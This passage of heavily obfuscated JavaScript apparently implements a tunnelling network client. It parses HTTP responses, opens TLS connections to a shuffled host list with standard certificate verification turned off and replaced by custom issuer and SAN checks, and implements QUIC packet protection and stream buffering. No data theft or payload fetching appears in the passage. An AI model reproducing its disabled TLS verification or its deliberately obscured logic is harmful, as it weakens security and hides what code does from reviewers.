                'XROXj': b[jn(0x1107)],
                'HSZae': b[jn(0x9c7)],
                'RNhBd': 'end',
                'NDrMc': b[jn(0xd9b)],
                'ubBaO': b[jn(0xacb)],
                'BOcXD': function (l, m) {
                    const jo = jn;
                    return b[jo(0x662)](l, m);
                },
                'pANoI': function (l) {
                    const jp = jn;
                    return b[jp(0xd75)](l);
                },
                'pRZWx': jn(0xc8a),
                'awiMc': function (l, m) {
                    const jq = jn;
                    return b[jq(0x92)](l, m);
                },
                'ZoRBF': b[jn(0x608)],
                'NzsTI': function (l, m) {
                    return b['noJoq'](l, m);
                },
                'uFxTd': function (l, m) {
                    const jr = jn;
                    return b[jr(0xe7b)](l, m);
                },
                'TneSs': function (l, m) {
                    const js = jn;
                    return b[js(0x74c)](l, m);
                },
                'CLNtx': function (l, m) {
                    const jt = jn;
                    return b[jt(0xa2c)](l, m);
                }
            };
        let g = Buffer[jn(0xd72)](0x0);
        const h = () => {
                const ju = jn;
                a[ju(0x99d)](f[ju(0xd65)], i), a[ju(0x99d)](f[ju(0x5c9)], j), a[ju(0x99d)](f[ju(0xd0a)], k), a[ju(0x99d)](f[ju(0x569)], k);
            }, i = l => {
                const jv = jn;
                g = g[jv(0x77b)] ? Buffer[jv(0x10da)]([
                    g,
                    l
                ]) : l;
                const m = g[jv(0xa15)](f[jv(0xfc6)]);
                if (f[jv(0xad)](m, 0x0))
                    return;
                f['pANoI'](h);
                const n = g[jv(0x1b8)](0x0, m)[jv(0x1165)](f['pRZWx']), o = n[jv(0x136)]('\x0d\x0a'), p = o[0x0][jv(0x136)]('\x20'), q = parseInt(p[0x1], 0xa);
                if (!Number[jv(0xed)](q)) {
                    f['awiMc'](d, new Error(f[jv(0x80c)]));
                    return;
                }
                const r = [];
                for (let s = 0x1; f[jv(0xdd2)](s, o[jv(0x77b)]); s++) {
                    const t = o[s];
                    if (!t)
                        continue;
                    const u = t['indexOf'](':');
                    f[jv(0xfaa)](u, 0x0) && r['push']([
                        t[jv(0xb3a)](0x0, u)['trim'](),
                        t[jv(0xb3a)](f[jv(0xe09)](u, 0x1))[jv(0xa4d)]()
                    ]);
                }
                f[jv(0xcff)](c, {
                    'status': q,
                    'headers': r,
                    'rest': g[jv(0x1b8)](f['TneSs'](m, 0x4))
                });
            }, j = l => {
                const jw = jn;
                f[jw(0xbef)](h), f['CLNtx'](d, l);
            }, k = () => {
                const jx = jn;
                b[jx(0xd94)](h), b[jx(0xda2)](d, new Error('origin\x20closed\x20before\x20response\x20headers'));
            };
        a['on'](b[jn(0x1107)], i), a['on'](b[jn(0x9c7)], j), a['on'](b[jn(0x4ac)], k), a['on'](jn(0x23b), k);
    });
}
function a0bI(a) {
    const jy = a0dc, b = {
            'nByEj': 'dns:',
            'JeqLW': jy(0x4a1),
            'nKefq': jy(0x7c8),
            'ryCzL': function (f, g) {
                return f !== g;
            },
            'yNORu': jy(0x1ae),
            'lKLiD': function (f, g) {
                return f + g;
            },
            'FbVeS': jy(0x94d),
            'ZQFBd': function (f, g) {
                return f(g);
            },
            'uatzN': jy(0x254),
            'VwMCo': jy(0xad2),
            'hBkme': jy(0xd8e),
            'kkHGl': 'subject\x20CN\x20mismatch'
        };
    if (!a || !a[jy(0xdfb)])
        return b[jy(0xefd)];
    if (b[jy(0x105c)](a['issuer']['O'], b[jy(0xc8d)]))
        return b[jy(0x30f)](b[jy(0x1ea)], a[jy(0xdfb)]['O'] || '');
    if (!b[jy(0xc3d)](String, a[jy(0xdfb)]['OU'] || '')['startsWith'](b['uatzN']))
        return b[jy(0xbf3)] + (a[jy(0xdfb)]['OU'] || '');
    if (!a['subject'] || b[jy(0x105c)](a['subject']['CN'], b[jy(0xb91)]))
        return b[jy(0x35b)];
    const c = b[jy(0xc3d)](String, a['subjectaltname'] || '')[jy(0x136)](',')[jy(0xd29)](f => f[jy(0xa4d)]()[jy(0x9f4)]()), d = c[jy(0xc84)](f => {
            const jz = jy;
            if (!f[jz(0x1071)](b['nByEj']))
                return ![];
            const g = f['slice'](0x4);
            return g === b[jz(0x60b)] || g === jz(0xbec) || g['startsWith']('*.') && b['JeqLW'][jz(0x7f9)](g[jz(0xb3a)](0x1));
        });
    if (!d)
        return jy(0x10a8);
    return null;
}
function a0bJ(a, b) {
    const jA = a0dc, c = {
            'REJXO': function (h, i) {
                return h + i;
            },
            'vWXtQ': jA(0x553),
            'bhMeL': function (h, i) {
                return h !== i;
            },
            'HOAPt': jA(0x162),
            'uiPyL': function (h, i) {
                return h > i;
            },
            'UZzgH': function (h, i) {
                return h(i);
            },
            'sRUpH': jA(0x4a1),
            'uBODg': jA(0x6a8),
            'Lyxwi': function (h, i) {
                return h + i;
            },
            'QkcjJ': jA(0x624),
            'lRVUT': jA(0x10ef),
            'dKEtl': function (h, i) {
                return h + i;
            },
            'dAMkB': jA(0xf8f),
            'AlKuH': function (h) {
                return h();
            }
        }, d = a0b2['slice']()[jA(0xc7d)](() => Math[jA(0xafe)]() - 0.5);
    let f = null;
    const g = async () => {
        const jF = jA;
        for (const h of d) {
            try {
                return await new Promise((i, j) => {
                    const jC = a0b, k = {
                            'QJjyY': function (m, n) {
                                return c['REJXO'](m, n);
                            },
                            'vQwbc': c['vWXtQ'],
                            'LYaLQ': function (m, n) {
                                const jB = a0b;
                                return c[jB(0xab9)](m, n);
                            },
                            'MUtom': c[jC(0xadd)],
                            'jndpS': function (m, n) {
                                const jD = jC;
                                return c[jD(0xdb3)](m, n);
                            },
                            'VFygy': function (m, n) {
                                return c['UZzgH'](m, n);
                            }
                        }, l = a0j['connect']({
                            'host': h,
                            'port': a0b3,
                            'ALPNProtocols': ['h2'],
                            'servername': c[jC(0x7fe)],
                            'rejectUnauthorized': ![]
                        });
                    l[jC(0x96f)](0x2710, () => l[jC(0x1df)](new Error(jC(0x7c3)))), l['on'](jC(0x384), j), l['on'](c[jC(0xfd7)], () => {
                        const jE = jC;
                        if (a) {
                            const n = a0bI(l['getPeerCertificate'](![]));
                            if (n) {
                                l[jE(0x1df)](new Error(k[jE(0x28a)](k[jE(0xaf3)], n)));
                                return;
                            }
                        }
                        const m = l[jE(0xfbc)];
                        if (m && k[jE(0x1079)](m, 'h2')) {
                            l[jE(0x1df)](new Error(k['MUtom']));
                            return;
                        }
                        k['jndpS'](a0cP, 0x0) ? l[jE(0x96f)](a0cP, () => l[jE(0x1df)](new Error(jE(0x7df)))) : l[jE(0x96f)](0x0), b['info'](k[jE(0x28a)](k[jE(0x28a)](jE(0x467), h), ':') + a0b3), k[jE(0xc77)](i, l);
                    });
                });
            } catch (i) {
                f = i, b[jF(0x113d)](c[jF(0xf3d)](c[jF(0xb06)](c[jF(0x5f2)], h), c[jF(0xc28)]) + i);
            }
        }
        throw new Error(c[jF(0xc73)](c[jF(0x117f)], f));
    };
    return c['AlKuH'](g);
}
const a0bK = Buffer[a0dc(0x877)](a0dc(0x8f6), 'hex'), a0bL = Buffer[a0dc(0x877)](a0dc(0x8d7), a0dc(0xc41)), a0bM = Buffer['concat']([
        a0bK,
        Buffer[a0dc(0x877)]('01', a0dc(0xc8a))
    ]), a0bN = Buffer[a0dc(0x10da)]([
        a0bL,
        Buffer['from']('01', a0dc(0xc8a))
    ]), a0bO = {
        'http': 0x0,
        'websocket': 0x1,
        'tcp': 0x2
    }, a0bP = 'HttpMethod', a0bQ = a0dc(0x660), a0bR = 'HttpStatus', a0bS = a0dc(0x242), a0bT = 0x1, a0bU = a0dc(0x2c7), a0bV = a0dc(0xab5), a0bW = Buffer[a0dc(0x877)]('38762cf7f55934b34d179ae6a4c80cadccbb7f0a', a0dc(0xc41)), a0bX = Buffer[a0dc(0x877)](a0dc(0xe0a), a0dc(0xc41)), a0bY = 0x10, a0bZ = 0x4, a0c0 = 0x4d0, a0c1 = 0x4b0, a0c2 = 0x0, a0c3 = 0x1, a0c4 = 0x2, a0c5 = [
        a0dc(0x83d),
        a0dc(0x105a),
        'one-rtt'
    ], a0c6 = {
        'padding': 0x0,
        'ping': 0x1,
        'ack': 0x2,
        'ackEcn': 0x3,
        'resetStream': 0x4,
        'stopSending': 0x5,
        'crypto': 0x6,
        'newToken': 0x7,
        'stream': 0x8,
        'maxData': 0x10,
        'maxStreamData': 0x11,
        'maxStreamsBidi': 0x12,
        'maxStreamsUni': 0x13,
        'newConnectionId': 0x18,
        'retireConnectionId': 0x19,
        'pathChallenge': 0x1a,
        'pathResponse': 0x1b,
        'transportClose': 0x1c,
        'applicationClose': 0x1d,
        'handshakeDone': 0x1e,
        'datagram': 0x30,
        'datagramLen': 0x31
    }, a0c7 = {
        'originalDestinationConnectionId': 0x0,
        'maxIdleTimeout': 0x1,
        'statelessResetToken': 0x2,
        'maxUdpPayloadSize': 0x3,
        'initialMaxData': 0x4,
        'initialMaxStreamDataBidiLocal': 0x5,
        'initialMaxStreamDataBidiRemote': 0x6,
        'initialMaxStreamDataUni': 0x7,
        'initialMaxStreamsBidi': 0x8,
        'initialMaxStreamsUni': 0x9,
        'ackDelayExponent': 0xa,
        'maxAckDelay': 0xb,
        'disableActiveMigration': 0xc,
        'activeConnectionIdLimit': 0xe,
        'initialSourceConnectionId': 0xf,
        'retrySourceConnectionId': 0x10,
        'maxDatagramFrameSize': 0x20
    };
function a0c8(a) {
    const jG = a0dc, b = {
            'vlTrE': function (d, f) {
                return d(f);
            },
            'pkozW': function (d, f) {
                return d < f;
            },
            'QHEpa': function (d, f) {
                return d < f;
            }
        }, c = b[jG(0x84d)](BigInt, a);
    if (c < 0x40n)
        return 0x1;
    if (b[jG(0x886)](c, 0x4000n))
        return 0x2;
    if (b['QHEpa'](c, 0x40000000n))
        return 0x4;
    return 0x8;
}
function a0c9(a) {
    const jH = a0dc, b = {
            'cLatW': function (j, k) {
                return j(k);
            },
            'fTHPC': function (j, k) {
                return j < k;
            },
            'ISpJI': function (j, k) {
                return j < k;
            },
            'JTzCD': function (j, k) {
                return j - k;
            },
            'EuujD': function (j, k) {
                return j > k;
            },
            'aIYYr': function (j, k) {
                return j(k);
            },
            'fOrdp': function (j, k) {
                return j(k);
            }
        }, c = b['cLatW'](BigInt, a);
    let d, f, g;
    if (b[jH(0xb21)](c, 0x40n))
        f = 0x1, g = 0x0;
    else {
        if (b['ISpJI'](c, 0x4000n))
            f = 0x2, g = 0x40;
        else
            b[jH(0x8c5)](c, 0x40000000n) ? (f = 0x4, g = 0x80) : (f = 0x8, g = 0xc0);
    }
    d = Buffer[jH(0xd72)](f);
    let h = c;
    for (let j = b[jH(0x16b)](f, 0x1); b['EuujD'](j, 0x0); j--) {
        d[j] = b['aIYYr'](Number, h & 0xffn), h >>= 0x8n;
    }
    return d[0x0] = b[jH(0x6ce)](Number, h) | g, d;
}
function a0ca(a, b) {
    const jI = a0dc, c = {
            'eEeFR': function (h, j) {
                return h - j;
            },
            'qokeZ': function (h, j) {
                return h << j;
            },
            'vILqx': function (h, j) {
                return h >> j;
            },
            'MeWmu': function (h, j) {
                return h < j;
            },
            'mbrhM': function (h, j) {
                return h(j);
            },
            'fmGEz': function (h, j) {
                return h & j;
            },
            'BACwx': function (h, j) {
                return h < j;
            },
            'QJzQv': function (h, j) {
                return h | j;
            },
            'Iltjr': function (h, j) {
                return h(j);
            },
            'ptqbO': function (h, j) {
                return h + j;
            }
        };
    if (c['eEeFR'](a[jI(0x77b)], b) < 0x1)
        return null;
    const d = a[b], f = c[jI(0x386)](0x1, c[jI(0x3ae)](d, 0x6));
    if (c[jI(0x9d5)](a[jI(0x77b)] - b, f))
        return null;
    let g = c[jI(0xe08)](BigInt, c[jI(0x8e)](d, 0x3f));
    for (let h = 0x1; c['BACwx'](h, f); h++) {
        g = c[jI(0x423)](g << 0x8n, c[jI(0x359)](BigInt, a[c[jI(0x189)](b, h)]));
    }
    return [
        g,
        f
    ];
}
class a0cb {
    constructor() {
        const jJ = a0dc;
        this[jJ(0xde8)] = [];
    }
    ['byte'](a) {
        const jK = a0dc, b = {
                'gVXNp': function (c, d) {
                    return c & d;
                }
            };
        return this['parts'][jK(0x685)](Buffer[jK(0x877)]([b['gVXNp'](a, 0xff)])), this;
    }
    [a0dc(0x18f)](a) {
        const jL = a0dc;
        return this[jL(0xde8)]['push'](Buffer[jL(0x4ae)](a) ? a : Buffer[jL(0x877)](a)), this;
    }
    ['fixed'](a, b) {
        const jM = a0dc, c = {
                'kYlIz': function (f, g) {
                    return f - g;
                },
                'jZJSk': function (f, g) {
                    return f >= g;
                },
                'NAUaa': function (f, g) {
                    return f & g;
                }
            }, d = Buffer[jM(0xd72)](b);
        for (let f = c[jM(0x790)](b, 0x1); c[jM(0x85d)](f, 0x0); f--) {
            d[f] = Number(c['NAUaa'](a, 0xffn)), a >>= 0x8n;
        }
        return this['parts'][jM(0x685)](d), this;
    }
    ['u8'](a) {
        const jN = a0dc, b = {
                'qKKap': function (c, d) {
                    return c & d;
                }
            };
        return this['parts'][jN(0x685)](Buffer[jN(0x877)]([b[jN(0x7db)](a, 0xff)])), this;
    }
    [a0dc(0xa3d)](a) {
        const jO = a0dc, b = {
                'aZEdY': function (d, f) {
                    return d & f;
                }
            }, c = Buffer[jO(0xd72)](0x2);
        return c['writeUInt16BE'](b[jO(0xd38)](a, 0xffff), 0x0), this[jO(0xde8)]['push'](c), this;
    }
    [a0dc(0xe31)](a) {
        const jP = a0dc, b = {
                'TFrIR': function (d, f) {
                    return d >>> f;
                }
            }, c = Buffer[jP(0xd72)](0x4);
        return c[jP(0x62e)](b[jP(0xce0)](a, 0x0), 0x0), this[jP(0xde8)]['push'](c), this;
    }
    [a0dc(0x9af)](a) {
        const jQ = a0dc;
        return this[jQ(0xde8)][jQ(0x685)](a0c9(a)), this;
    }
    ['build']() {
        const jR = a0dc;
        return Buffer[jR(0x10da)](this[jR(0xde8)]);
    }
}
class a0cc {
    constructor(a) {
        const jS = a0dc;
        this['buffer'] = a, this[jS(0xfda)] = 0x0;
    }
    get [a0dc(0x5a8)]() {
        const jT = a0dc, a = {
                'IhpCt': function (b, c) {
                    return b - c;
                }
            };
        return a['IhpCt'](this['buffer'][jT(0x77b)], this[jT(0xfda)]);
    }
    [a0dc(0xc1b)]() {
        const jU = a0dc, a = this[jU(0xce1)][this[jU(0xfda)]];
        return this[jU(0xfda)] += 0x1, a;
    }
    [a0dc(0xa3d)]() {
        const jV = a0dc, a = this[jV(0xce1)]['readUInt16BE'](this[jV(0xfda)]);
        return this[jV(0xfda)] += 0x2, a;
    }
    [a0dc(0xa01)]() {
        const jW = a0dc, a = this[jW(0xce1)][jW(0x702)](this['pos'], 0x3);
        return this[jW(0xfda)] += 0x3, a;
    }
    ['u32']() {
        const jX = a0dc, a = this[jX(0xce1)][jX(0x8eb)](this[jX(0xfda)]);
        return this[jX(0xfda)] += 0x4, a;
    }
    [a0dc(0x18f)](a) {
        const jY = a0dc, b = this[jY(0xce1)][jY(0x1b8)](this['pos'], this[jY(0xfda)] + a);
        return this[jY(0xfda)] += a, b;
    }
    [a0dc(0x9af)]() {
        const jZ = a0dc, a = {
                'mrmsP': function (c, d) {
                    return c === d;
                },
                'rTkeG': jZ(0x8a1)
            }, b = a0ca(this[jZ(0xce1)], this[jZ(0xfda)]);
        if (a[jZ(0x7cd)](b, null))
            throw new Error(a[jZ(0x20b)]);
        return this[jZ(0xfda)] += b[0x1], b[0x0];
    }
    ['number']() {
        const k0 = a0dc, a = {
                'fLUOq': function (c, d) {
                    return c > d;
                },
                'QJnnX': function (c, d) {
                    return c(d);
                },
                'jWkIL': function (c, d) {
                    return c(d);
                }
            }, b = this[k0(0x9af)]();
        if (a['fLUOq'](b, a[k0(0xc25)](BigInt, Number[k0(0xc7f)])))
            return Number[k0(0xc7f)];
        return a[k0(0x1033)](Number, b);
    }
}
function a0cd(a, b, c) {
    const k1 = a0dc;
    return a0k['createHmac'](a, b)[k1(0xb10)](c)['digest']();
}
function a0ce(a, b, c, d) {
    const k2 = a0dc, f = {
            'vwIwH': function (j, k) {
                return j < k;
            }
        }, g = [];
    let h = Buffer[k2(0xd72)](0x0), i = 0x1;
    while (f[k2(0x23e)](g[k2(0x1039)]((j, k) => j + k[k2(0x77b)], 0x0), d)) {
        h = a0k[k2(0xbc3)](a, b)[k2(0xb10)](Buffer[k2(0x10da)]([
            h,
            c,
            Buffer[k2(0x877)]([i])
        ]))[k2(0xf11)](), g[k2(0x685)](h), i++;
    }
    return Buffer[k2(0x10da)](g)[k2(0x1b8)](0x0, d);
}
function a0cf(a, b, c, d, f) {
    const k3 = a0dc, g = {
            'cczXR': k3(0x729),
            'KWink': function (k, l) {
                return k & l;
            },
            'BUmzD': function (k, l) {
                return k >> l;
            },
            'DkuFy': function (k, l, m, n, o) {
                return k(l, m, n, o);
            }
        }, h = Buffer[k3(0x10da)]([
            Buffer[k3(0x877)](g['cczXR'], 'utf8'),
            Buffer[k3(0x877)](c, 'utf8')
        ]), i = d || Buffer['alloc'](0x0), j = Buffer[k3(0x10da)]([
            Buffer[k3(0x877)]([
                g['KWink'](g[k3(0x71b)](f, 0x8), 0xff),
                f & 0xff
            ]),
            Buffer[k3(0x877)]([h[k3(0x77b)]]),
            h,
            Buffer[k3(0x877)]([i[k3(0x77b)]]),
            i
        ]);
    return g['DkuFy'](a0ce, a, b, j, f);
}
class a0cg {
    constructor(a, b, c) {
        const k4 = a0dc, d = {
                'NTqDY': function (g, h) {
                    return g === h;
                },
                'rtnEP': k4(0xe5b),
                'ZTfYa': function (g, h, i, j, k, l) {
                    return g(h, i, j, k, l);
                },
                'rWaSs': function (g, h, i, j, k, l) {
                    return g(h, i, j, k, l);
                },
                'SodHN': 'quic\x20hp',
                'jgpjA': function (g, h) {
                    return g === h;
                }
            };
        this[k4(0x9bc)] = a, this[k4(0x3f3)] = b, this['secret'] = c;
        const f = d[k4(0xeeb)](b, d[k4(0x66b)]) ? 0x20 : 0x10;
        this[k4(0x1164)] = d[k4(0xa7f)](a0cf, a, c, k4(0x118c), Buffer[k4(0xd72)](0x0), f), this['iv'] = d['rWaSs'](a0cf, a, c, k4(0xf76), Buffer[k4(0xd72)](0x0), 0xc), this['hpKey'] = a0cf(a, c, d['SodHN'], Buffer[k4(0xd72)](0x0), f), this[k4(0x508)] = d[k4(0xe11)](f, 0x20) ? k4(0xa61) : k4(0x843), this[k4(0x2da)] = 0x10;
    }
    [a0dc(0x8b2)](a) {
        const k5 = a0dc, b = {
                'PNTFX': function (f, g) {
                    return f < g;
                },
                'VkGsb': function (f, g) {
                    return f(g);
                }
            }, c = Buffer['from'](this['iv']);
        let d = BigInt(a);
        for (let f = 0x0; b['PNTFX'](f, 0x8); f++) {
            c[0xb - f] ^= b[k5(0xa85)](Number, d & 0xffn), d >>= 0x8n;
        }
        return c;
    }
    ['mask'](a) {
        const k6 = a0dc, b = a0k[k6(0x3de)](this[k6(0x508)], this[k6(0x1042)], null);
        return b[k6(0x54c)](![]), Buffer['concat']([
            b[k6(0xb10)](a),
            b[k6(0xc02)]()
        ])[k6(0x1b8)](0x0, 0x5);
    }
    [a0dc(0x469)](a, b, c) {
        const k7 = a0dc, d = a0k[k7(0x3de)](this['cipher'], this['key'], this[k7(0x8b2)](a));
        d[k7(0x548)](b);
        const f = Buffer['concat']([
                d[k7(0xb10)](c),
                d[k7(0xc02)]()
            ]), g = d['getAuthTag']();
        return Buffer[k7(0x10da)]([
            f,
            g
        ]);
    }
    [a0dc(0x9e9)](a, b, c) {
        const k8 = a0dc, d = {
                'swTNy': function (g, h) {
                    return g - h;
                }
            }, f = a0k[k8(0x987)](this[k8(0x3f3)], this[k8(0x1164)], this['nonce'](a));
        return f[k8(0x548)](b), f[k8(0x1d3)](c['subarray'](d[k8(0xd08)](c[k8(0x77b)], this[k8(0x2da)]))), Buffer[k8(0x10da)]([
            f[k8(0xb10)](c[k8(0x1b8)](0x0, c[k8(0x77b)] - this[k8(0x2da)])),
            f[k8(0xc02)]()
        ]);
    }
}
function a0ch(a, b) {
    const k9 = a0dc, c = {
            'sKVxI': function (f, g, h, i, j, k) {
                return f(g, h, i, j, k);
            },
            'sWULH': k9(0x431)
        }, d = new a0cg(a[k9(0x9bc)], a[k9(0x3f3)], c['sKVxI'](a0cf, a[k9(0x9bc)], a['secret'], c[k9(0x15f)], Buffer['alloc'](0x0), a[k9(0x39c)][k9(0x77b)]));
    return b && (d[k9(0x1042)] = a[k9(0x1042)]), d;
}
function a0ci(a, b) {
    const ka = a0dc, c = {
            'nGzzv': ka(0x638),
            'ITtpu': ka(0xc1),
            'Ppwwh': ka(0xefe),
            'QUNzV': function (i, j, k, l, m, n) {
                return i(j, k, l, m, n);
            }
        }, d = ka(0xd5d), f = a0cd(d, a0bW, a), g = b ? c[ka(0xde)] : c['ITtpu'], h = b ? ka(0xc1) : c[ka(0xde)];
    return {
        'send': new a0cg(d, c[ka(0xc4a)], c['QUNzV'](a0cf, d, f, g, Buffer[ka(0xd72)](0x0), 0x20)),
        'recv': new a0cg(d, c[ka(0xc4a)], c[ka(0xd3d)](a0cf, d, f, h, Buffer[ka(0xd72)](0x0), 0x20))
    };
}
function a0cj(a, b, c) {
    const kb = a0dc, d = {
            'bKgTF': function (g, h) {
                return g <= h;
            },
            'ASogO': function (g, h) {
                return g >= h;
            },
            'GCgJA': function (g, h) {
                return g < h;
            },
            'lFBUv': function (g, h) {
                return g - h;
            },
            'jSXdQ': function (g, h) {
                return g > h;
            }
        }, f = [];
    for (const g of a) {
        const h = g[kb(0xed8)], i = g[kb(0xed8)] + g['length'];
        if (d[kb(0xdf2)](i, b) || d[kb(0xe56)](h, c)) {
            f[kb(0x685)](g);
            continue;
        }
        d[kb(0xb99)](h, b) && f[kb(0x685)]({
            'start': h,
            'length': d[kb(0xcf1)](b, h)
        }), d[kb(0xc1c)](i, c) && f[kb(0x685)]({
            'start': c,
            'length': i - c
        });
    }
    return f;
}
function a0ck(c, d) {
    const kc = a0dc, f = {
            'FKDtC': function (i, j) {
                return i - j;
            },
            'pRSXc': function (i, j) {
                return i + j;
            },
            'twxEf': function (i, j) {
                return i <= j;
            }
        }, g = c[kc(0x10da)](d)[kc(0xc7d)]((i, j) => i[kc(0xed8)] - j[kc(0xed8)]), h = [];
    for (const i of g) {
        const j = h[kc(0x77b)] ? h[f[kc(0x41f)](h[kc(0x77b)], 0x1)] : null, k = f['pRSXc'](i[kc(0xed8)], i['length']);
        j && f[kc(0xa31)](i[kc(0xed8)], f[kc(0x8ba)](j[kc(0xed8)], j[kc(0x77b)])) ? j[kc(0x77b)] = Math[kc(0xab7)](j[kc(0x77b)], k - j[kc(0xed8)]) : h[kc(0x685)]({
            'start': i[kc(0xed8)],
            'length': i[kc(0x77b)]
        });
    }
    return h;
}
class a0cl {
    constructor(a) {
        const kd = a0dc, b = { 'zdUhI': kd(0x10a5) }, c = b[kd(0xd84)][kd(0x136)]('|');
        let d = 0x0;
        while (!![]) {
            switch (c[d++]) {
            case '0':
                this[kd(0x257)] = ![];
                continue;
            case '1':
                this[kd(0xf1a)] = [];
                continue;
            case '2':
                this['finUnacked'] = ![];
                continue;
            case '3':
                this[kd(0x1f5)] = [];
                continue;
            case '4':
                this[kd(0xe7a)] = 0x0;
                continue;
            case '5':
                this[kd(0x349)] = a;
                continue;
            case '6':
                this[kd(0xb72)] = Buffer[kd(0xd72)](0x0);
                continue;
            }
            break;
        }
    }
    get ['sentEnd']() {
        const ke = a0dc;
        return this[ke(0xb72)][ke(0x77b)];
    }
    [a0dc(0xbf1)](a, b) {
        const kf = a0dc, c = {
                'QjsUX': function (d, f) {
                    return d - f;
                }
            };
        a['length'] && (this[kf(0xb72)] = Buffer['concat']([
            this['data'],
            a
        ]), this[kf(0x1f5)][kf(0x685)]({
            'start': c[kf(0xa87)](this[kf(0xb72)][kf(0x77b)], a[kf(0x77b)]),
            'length': a[kf(0x77b)]
        })), b && (this['fin'] = !![], this[kf(0x426)] = !![]);
    }
    [a0dc(0xa04)](a) {
        const kg = a0dc, b = {
                'jKjWp': function (g, h) {
                    return g + h;
                },
                'sXwlQ': function (g, h) {
                    return g < h;
                }
            };
        if (!this[kg(0x1f5)]['length'] || a <= 0x0)
            return null;
        const c = this[kg(0x1f5)][0x0], d = Math[kg(0x640)](c[kg(0x77b)], a), f = {
                'start': c[kg(0xed8)],
                'length': d
            };
        return c['start'] += d, c['length'] -= d, !c['length'] && this[kg(0x1f5)][kg(0x78d)](), f[kg(0x18f)] = this[kg(0xb72)][kg(0x1b8)](f['start'], b[kg(0x7c4)](f[kg(0xed8)], d)), f[kg(0x1030)] = b[kg(0x1090)](f[kg(0xed8)], this[kg(0xe7a)]), this[kg(0xe7a)] = Math[kg(0xab7)](this[kg(0xe7a)], f[kg(0xed8)] + d), this[kg(0xf1a)] = a0ck(this[kg(0xf1a)], [{
                'start': f[kg(0xed8)],
                'length': d
            }]), f;
    }
    [a0dc(0xf4d)]() {
        const kh = a0dc;
        if (!this[kh(0x257)] || !this[kh(0x426)] || this['pending'][kh(0x77b)] || this['unacked'][kh(0x77b)])
            return ![];
        return this[kh(0x426)] = ![], !![];
    }
    [a0dc(0x814)](a, b, c) {
        const ki = a0dc, d = {
                'ztaKv': function (f, g) {
                    return f >= g;
                }
            };
        this[ki(0xf1a)] = a0cj(this[ki(0xf1a)], a, a + b), c && this['fin'] && d[ki(0xddb)](a + b, this[ki(0xb72)][ki(0x77b)]) && (this['finUnacked'] = ![]), this[ki(0x349)][ki(0xd6e)]();
    }
    [a0dc(0x6d1)]() {
        const kj = a0dc, a = {
                'qyLrB': function (b, c, d) {
                    return b(c, d);
                }
            };
        this['unacked'][kj(0x77b)] && (this['frontier'] = this[kj(0xf1a)][0x0][kj(0xed8)], this[kj(0x1f5)] = a[kj(0x440)](a0ck, this[kj(0x1f5)], this['unacked'])[kj(0xc7d)]((c, d) => c[kj(0xed8)] - d[kj(0xed8)]), this['unacked'] = []), this[kj(0x257)] && (this[kj(0x426)] = !![]);
    }
    [a0dc(0x6f9)](a) {
        const kk = a0dc, b = {
                'LgUYM': function (c, d, f, g) {
                    return c(d, f, g);
                },
                'ClLuY': function (c, d) {
                    return c + d;
                },
                'WNbIC': function (c, d, f) {
                    return c(d, f);
                }
            };
        for (const c of a) {
            if (!c['length']) {
                c['fin'] && this['fin'] && (this['finUnacked'] = !![]);
                continue;
            }
            this[kk(0xf1a)] = b[kk(0x767)](a0cj, this['unacked'], c['start'], b[kk(0xfaf)](c[kk(0xed8)], c['length'])), this[kk(0x1f5)] = b['WNbIC'](a0ck, this[kk(0x1f5)], [{
                    'start': c['start'],
                    'length': c[kk(0x77b)]
                }])['sort']((d, f) => d['start'] - f[kk(0xed8)]);
        }
    }
    [a0dc(0xaaa)]() {
        const kl = a0dc;
        return !this['pending']['length'] && !this['unacked'][kl(0x77b)] && !this['finUnacked'];
    }
}
class a0cm {
    constructor() {
        const km = a0dc;
        this[km(0x3cc)] = 0x0, this[km(0x1f5)] = [];
    }
    [a0dc(0x171)](a, b) {
        const kn = a0dc, c = {
                'DFfTA': function (f, g) {
                    return f + g;
                },
                'dOgqm': function (f, g) {
                    return f < g;
                },
                'McXOj': function (f, g) {
                    return f - g;
                },
                'teOKh': function (f, g) {
                    return f >= g;
                },
                'zBNDB': function (f, g) {
                    return f !== g;
                }
            };
        if (a > c[kn(0x1036)](this[kn(0x3cc)], 0x100000))
            return Buffer[kn(0xd72)](0x0);
        if (c[kn(0x281)](a, this[kn(0x3cc)])) {
            const f = c[kn(0x9be)](this[kn(0x3cc)], a);
            if (c[kn(0xf20)](f, b[kn(0x77b)]))
                return Buffer[kn(0xd72)](0x0);
            b = b[kn(0x1b8)](f), a = this['contiguous'];
        }
        if (!b[kn(0x77b)])
            return Buffer[kn(0xd72)](0x0);
        if (c[kn(0x9b7)](a, this[kn(0x3cc)]))
            return this[kn(0x1f5)][kn(0x685)]({
                'start': a,
                'bytes': Buffer[kn(0x877)](b)
            }), Buffer['alloc'](0x0);
        const d = [b];
        this[kn(0x3cc)] += b[kn(0x77b)];
        for (let g = !![]; g;) {
            g = ![];
            for (let h = 0x0; c[kn(0x281)](h, this[kn(0x1f5)][kn(0x77b)]); h++) {
                if (this[kn(0x1f5)][h][kn(0xed8)] === this['contiguous']) {
                    d[kn(0x685)](this[kn(0x1f5)][h]['bytes']), this[kn(0x3cc)] += this['pending'][h]['bytes'][kn(0x77b)], this[kn(0x1f5)][kn(0xedd)](h, 0x1), g = !![];
                    break;
                }
            }
        }
        return Buffer[kn(0x10da)](d);
    }
}
function a0cn(a, b, c, d) {
    const ko = a0dc, f = {
            'ejuRZ': function (j, k) {
                return j < k;
            },
            'DZRDq': function (j, k) {
                return j + k;
            },
            'AGgzC': function (j, k) {
                return j & k;
            },
            'zZLJV': function (j, k) {
                return j < k;
            },
            'gePju': function (j, k) {
                return j + k;
            }
        };
    if (f[ko(0x985)](b['length'], f[ko(0x103c)](f[ko(0x103c)](c, 0x4), a0bY)))
        return null;
    const g = a[ko(0xf6d)](b[ko(0x1b8)](f[ko(0x103c)](c, 0x4), f[ko(0x103c)](f[ko(0x103c)](c, 0x4), a0bY))), h = Buffer[ko(0x877)](b);
    h[0x0] ^= f['AGgzC'](g[0x0], d ? 0xf : 0x1f);
    for (let j = 0x0; f[ko(0x348)](j, a0bZ); j++) {
        h[f[ko(0x58b)](c, j)] ^= g[f[ko(0x58b)](0x1, j)];
    }
    return h;
}
function a0co(a, b, c, d) {
    const kp = a0dc, f = {
            'yMdee': function (l, m) {
                return l < m;
            },
            'pNvey': function (l, m) {
                return l + m;
            },
            'PvBHC': function (l, m) {
                return l & m;
            },
            'tTqok': function (l, m) {
                return l + m;
            },
            'TNnQh': function (l, m) {
                return l * m;
            },
            'vUGch': function (l, m) {
                return l + m;
            },
            'Hpehv': function (l, m) {
                return l + m;
            }
